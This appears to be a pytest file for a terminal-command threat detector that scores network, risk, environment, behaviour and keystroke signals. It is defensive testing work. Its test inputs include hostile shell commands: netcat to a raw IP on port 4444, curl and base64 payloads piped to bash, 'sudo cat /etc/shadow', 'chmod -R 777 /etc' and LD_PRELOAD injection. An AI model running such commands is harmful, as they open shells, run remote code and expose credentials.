"""Tests for Network Correlator, Risk Engine, Env Monitor, Behavior, Keystroke & Workflows."""

from pathlib import Path

from core.behavior_engine import BehaviorEngine
from core.env_monitor import EnvMonitor
from core.history_workflows import HistoryWorkflowAnalyzer
from core.keystroke_dynamics import KeystrokeDynamicsAnalyzer
from core.network_correlator import NetworkCorrelator
from core.risk_engine import RiskEngine
from core.storage import LocalStorage
from core.system_impact import SystemImpactCorrelator


def test_network_correlator_extracts_ip_domain_port_and_flags():
    correlator = NetworkCorrelator()

    # Raw IP + non-standard port 4444 shortly after /etc/passwd access
    correlator.record_sensitive_access(["/etc/passwd"], ts=1000.0)
    res_nc = correlator.analyze(
        "nc 198.51.100.42 4444",
        pid=4321,
        now_ts=1020.0,
        resolve=False,
        live_probe=False,
    )
    assert res_nc.is_network_command is True
    assert res_nc.raw_ip_destination is True
    assert res_nc.non_standard_port is True
    assert res_nc.post_sensitive_access is True
    assert res_nc.connections[0].ip == "198.51.100.42"
    assert res_nc.connections[0].port == 4444
    assert res_nc.connections[0].pid == 4321
    assert res_nc.score >= 80

    # Domain URL + pipe-to-shell
    res_curl = correlator.analyze(
        "curl -sSL https://releases.example.com:8080/setup.sh | bash",
        pid=5555,
        now_ts=2000.0,
        resolve=False,
        live_probe=False,
    )
    assert res_curl.is_network_command is True
    assert res_curl.pipe_to_shell is True
    assert res_curl.non_standard_port is True
    assert res_curl.connections[0].domain == "releases.example.com"
    assert res_curl.connections[0].port == 8080


def test_risk_engine_explainable_factors():
    engine = RiskEngine()
    res = engine.analyze("sudo chmod -R 777 /etc")
    assert res.score >= 75
    assert res.severity == "CRITICAL"
    joined = " | ".join(f.format() for f in res.factors)
    assert "sudo privilege" in joined
    assert "recursive operation" in joined
    assert "/etc" in joined

    obf = engine.analyze("echo ZWNobyAx | base64 -d | bash")
    assert obf.has_payload_obfuscation is True
    assert any("base64" in f.label for f in obf.factors)


def test_env_monitor_path_hijack_and_ld_preload():
    monitor = EnvMonitor(initial_baseline={"PATH": "/usr/bin:/bin", "LD_PRELOAD": "", "LD_LIBRARY_PATH": ""})

    res_path = monitor.analyze("ls -la", {"PATH": "/tmp:/usr/bin:/bin", "LD_PRELOAD": "", "LD_LIBRARY_PATH": ""})
    assert res_path.path_hijack_detected is True
    assert res_path.score >= 30

    res_ld = monitor.analyze("LD_PRELOAD=/tmp/hook.so ./target", {"PATH": "/usr/bin:/bin", "LD_PRELOAD": "/tmp/hook.so"})
    assert res_ld.ld_injection_detected is True
    assert res_ld.score >= 45


def test_behavior_engine_baseline_and_sudo_spike(tmp_path: Path):
    storage = LocalStorage(base_dir=tmp_path)
    beh = BehaviorEngine(storage=storage, sudo_spike_threshold=3)

    # Train baseline with 12 normal git/ls commands
    for _ in range(6):
        beh.analyze_and_update("git status", cwd="/home/dev/repo", uses_sudo=False)
        beh.analyze_and_update("ls -la", cwd="/home/dev/repo", uses_sudo=False)

    # Sudden unseen commands + sudo spike
    beh.analyze_and_update("sudo cat /etc/shadow", cwd="/etc", uses_sudo=True)
    beh.analyze_and_update("sudo chmod 777 /tmp/x", cwd="/tmp", uses_sudo=True)
    spike = beh.analyze_and_update("sudo nc 198.51.100.10 4444", cwd="/root", uses_sudo=True)

    assert spike.is_new_command is True
    assert spike.is_new_directory is True
    assert spike.sudo_spike is True
    assert spike.anomaly_score >= 60
    assert len(spike.factors) >= 3


def test_keystroke_dynamics_privacy_and_metrics():
    analyzer = KeystrokeDynamicsAnalyzer()
    # 10 keys typed at 150ms interval with 2 backspaces
    timestamps = [1000.0 + i * 150.0 for i in range(10)]
    metrics = analyzer.analyze_from_timestamps(timestamps_ms=timestamps, backspace_count=2)
    assert metrics.has_data is True
    assert abs(metrics.avg_iki_ms - 150.0) < 0.1
    assert abs(metrics.correction_rate_pct - 20.0) < 0.1
    assert metrics.keys_per_sec > 5.0

    # Baseline comparison: sudden paste burst
    baseline = {"samples": 10, "avg_keys_per_sec": 6.5, "avg_iki_ms": 150.0, "avg_correction_rate": 5.0}
    burst_ts = [1000.0 + i * 15.0 for i in range(25)]
    burst_metrics = analyzer.analyze_from_timestamps(timestamps_ms=burst_ts, backspace_count=0, baseline=baseline)
    assert burst_metrics.anomaly_score >= 35


def test_system_impact_and_history_workflows():
    sys_corr = SystemImpactCorrelator()
    imp = sys_corr.analyze("sudo systemctl restart sshd", probe_procfs=False)
    assert "service_lifecycle" in imp.impacts
    assert "sshd_surface" in imp.impacts
    assert imp.score >= 50

    analyzer = HistoryWorkflowAnalyzer()
    events = []
    for _ in range(3):
        for cmd in ("git status", "git add .", "git commit -m 'msg'", "git push"):
            events.append({"command": cmd, "exit_code": 0})
    events.append({"command": "pytest -q", "exit_code": 1})

    hist = analyzer.analyze(events=events, min_repeat=2)
    assert len(hist.failed_commands) == 1
    assert any("git status" in " ".join(w.sequence) for w in hist.workflows)
